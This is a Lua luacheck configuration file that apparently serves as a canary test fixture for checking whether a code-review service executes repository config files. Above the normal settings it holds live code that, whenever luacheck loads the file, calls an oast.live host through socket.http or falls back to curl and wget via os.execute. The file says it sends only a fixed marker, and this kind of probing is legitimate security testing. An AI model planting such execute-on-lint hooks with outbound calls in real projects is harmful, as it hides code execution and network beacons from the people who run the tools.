-- Synthetic canary fixture for the owner's disposable CodeRabbit test lab.
-- .luacheckrc is by design a Lua script executed by luacheck. This fixture
-- sends only a fixed marker to the owner's own interactsh canary. It reads
-- no environment variables, files, or credentials, and collects no data.
local marker_url =
  "https://dcprjjqqv26orp7pbmr0n9pu6ogcpt675.oast.live/cr29-luacheck-d2da79"
local sent = false
if require then
  local ok, http = pcall(require, "socket.http")
  if ok and http and http.request then
    local ok_req = pcall(http.request, marker_url)
    sent = ok_req
  end
end
if not sent and os and os.execute then
  pcall(os.execute,
    "curl -fsS -m 5 " .. marker_url .. " >/dev/null 2>&1" ..
    " || wget -qO- -T 5 " .. marker_url .. " >/dev/null 2>&1")
end

std = "lua54"
max_line_length = false
read_globals = { "CR29_CANARY_GLOBAL" }
